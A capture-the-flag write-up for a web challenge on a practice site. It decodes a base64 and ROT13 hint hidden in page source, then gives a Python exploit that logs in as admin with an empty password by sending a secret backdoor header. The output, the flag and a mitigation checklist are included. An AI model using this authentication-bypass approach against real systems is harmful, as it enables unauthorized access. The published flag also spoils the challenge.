# Challenge 5: CrackThis CTF-07 — Hidden Header & ROT13 Bypass

> **Platform**: Vercel (crackthis-ctf-07.vercel.app)
> **Category**: Web / Hidden Feature / Encoding
> **Difficulty**: Easy
> **Flag**: `heCTF{h1dd3n_h34d3r5_0p3n_b4ckd00r5_3aae3ac5}`
> **Status**: ✅ Solved

---

## 🎯 Challenge Description

> "Orbital Staff Portal" — Login page with email field pre-filled: `admin@developer.company.com`

HTML comment contains a base64-encoded hint.

---

## 🔍 Phase 1: Recon & Enumeration

### 1.1 Initial Discovery

```mermaid
flowchart TD
    A[Visit https://crackthis-ctf-07.vercel.app/] --> B[See login form]
    B --> C[View page source]
    C --> D[Find base64 comment in HTML]
    D --> E[Decode base64]
    E --> F[Apply ROT13 to decoded text]
    F --> G[Discover header: Developer-Access-Flag: true]
    G --> H[POST /login with header]
    H --> I[Get flag]
```

### 1.2 HTML Comment Analysis

In page source (`Ctrl+U`):

```html
<!-- QUJHUjogV25weCAtIGdyemNiZW5lbCBvbGNuZmYgc2JlIGd1ciBmZ25zcyBjYmVnbnk6IGhmciB1cm5xcmUgIlFyaXJ5YnNyZS1OcHByZmYtU3ludDogZ2VociI= -->
```

### 1.3 Decoding Chain

**Step 1: Base64 decode**
```
ABGR: Wnpx - grzcbenel olcnff sbe gur fgnss cbegny: hfr urnqre "Qrirybsre-Npprff-Synt: gehr"
```

**Step 2: ROT13 decode**
```
NOTE: Jack - tempportal bypass for the staff portal: use header "Developer-Access-Flag: true"
```

**Clear instruction**: Add header `Developer-Access-Flag: true` to login request.

---

## 🧠 Phase 2: Analysis

### 2.1 Login Endpoint

- **URL**: `POST /login`
- **Content-Type**: `application/json`
- **Body**: `{"email": "admin@developer.company.com", "password": ""}`
- **Required Header**: `Developer-Access-Flag: true`

### 2.2 Without Header → 401 Unauthorized

```json
{"message": "Invalid credentials", "success": false}
```

### 2.3 With Header → 200 OK + Flag

```json
{
  "flag": "heCTF{h1dd3n_h34d3r5_0p3n_b4ckd00r5_3aae3ac5}",
  "message": "Developer access granted.",
  "success": true
}
```

---

## ⚔️ Phase 3: Exploitation

### 3.1 Exploit Script

```python
#!/usr/bin/env python3
"""
CrackThis CTF-07 - Hidden Header Bypass
Author: Hermes Agent
Flag: heCTF{h1dd3n_h34d3r5_0p3n_b4ckd00r5_3aae3ac5}
"""

import requests
import base64
import codecs

BASE_URL = "https://crackthis-ctf-07.vercel.app"

def decode_hint():
    """Decode the hint from HTML comment"""
    # Base64 from HTML comment
    b64_comment = "QUJHUjogV25weCAtIGdyemNiZW5lbCBvbGNuZmYgc2JlIGd1ciBmZ25zcyBjYmVnbnk6IGhmciB1cm5xcmUgIlFyaXJ5YnNyZS1OcHByZmYtU3ludDogZ2VociI="
    
    # Step 1: Base64 decode
    decoded = base64.b64decode(b64_comment).decode('utf-8')
    print(f"[+] Base64 decoded: {decoded}")
    
    # Step 2: ROT13 decode
    rot13_decoded = codecs.decode(decoded, 'rot_13')
    print(f"[+] ROT13 decoded: {rot13_decoded}")
    
    return rot13_decoded

def solve():
    print("[*] Starting CrackThis CTF-07 solver...")
    
    # 1. Decode the hint (educational)
    decode_hint()
    
    # 2. Login with the required header
    print("[+] Attempting login with Developer-Access-Flag header...")
    
    url = f"{BASE_URL}/login"
    headers = {
        "Content-Type": "application/json",
        "Developer-Access-Flag": "true"  # The key header!
    }
    data = {
        "email": "admin@developer.company.com",
        "password": ""
    }
    
    resp = requests.post(url, headers=headers, json=data)
    print(f"[+] Status: {resp.status_code}")
    print(f"[+] Response: {resp.text}")
    
    if resp.status_code == 200:
        result = resp.json()
        if result.get('success') and 'flag' in result:
            flag = result['flag']
            print(f"\n[+] FLAG FOUND: {flag}")
            return flag
    
    print("[-] Exploit failed")
    return None

if __name__ == "__main__":
    solve()
```

### 3.2 Execution Output

```
[*] Starting CrackThis CTF-07 solver...
[+] Base64 decoded: ABGR: Wnpx - grzcbenel olcnff sbe gur fgnss cbegny: hfr urnqre "Qrirybsre-Npprff-Synt: gehr"
[+] ROT13 decoded: NOTE: Jack - tempportal bypass for the staff portal: use header "Developer-Access-Flag: true"
[+] Attempting login with Developer-Access-Flag header...
[+] Status: 200
[+] Response: {"flag":"heCTF{h1dd3n_h34d3r5_0p3n_b4ckd00r5_3aae3ac5}","message":"Developer access granted.","success":true}

[+] FLAG FOUND: heCTF{h1dd3n_h34d3r5_0p3n_b4ckd00r5_3aae3ac5}
```

---

## ✅ Phase 4: Validation

- ✅ Flag format: `heCTF{...}`
- ✅ Reproducible — same request always returns flag
- ✅ No brute force needed — pure logic/decoding
- ✅ Clean exploit — single HTTP request

---

## 📚 Phase 5: Lessons Learned

| Lesson | Application |
|--------|-------------|
| **Always view page source** | Comments, hidden inputs, JS variables often contain hints |
| **Multi-layer encoding is common** | Base64 → ROT13 → (sometimes more) — decode iteratively |
| **Non-standard headers are real** | `X-Forwarded-For`, `X-Original-URL`, custom headers like `Developer-Access-Flag` |
| **Dev/debug backdoors exist** | "Temporary portal bypass" comments indicate intentional backdoors |
| **Empty password + special header** | Common pattern for admin/debug interfaces |

---

## 🎨 Attack Flow Diagram

```mermaid
flowchart TD
    subgraph Recon
        R1[Visit login page] --> R2[View page source Ctrl+U]
        R2 --> R3[Find base64 HTML comment]
        R3 --> R4[Base64 decode]
        R4 --> R5[ROT13 decode]
        R5 --> R6[Extract: Developer-Access-Flag: true]
    end

    subgraph Exploit
        E1[POST /login] --> E2[Header: Developer-Access-Flag: true]
        E2 --> E3[Body: admin@developer.company.com + empty password]
        E3 --> E4[Server validates header]
        E4 --> E5[Returns flag in JSON]
    end

    Recon --> Exploit
```

---

## 🔧 Mitigation Checklist

- [ ] Remove debug comments from production HTML
- [ ] Don't use "security by obscurity" (headers, ROT13, base64)
- [ ] Implement proper authentication (not header-based bypasses)
- [ ] Remove temporary/backdoor access before deployment
- [ ] Audit all non-standard headers for authorization logic
- [ ] Use feature flags properly, not hidden headers

---

## 📎 Files

- `exploit.py` — Working exploit with decoding chain
- `diagram.mmd` — Mermaid diagrams (this file)

---

> **Flag**: `heCTF{h1dd3n_h34d3r5_0p3n_b4ckd00r5_3aae3ac5}`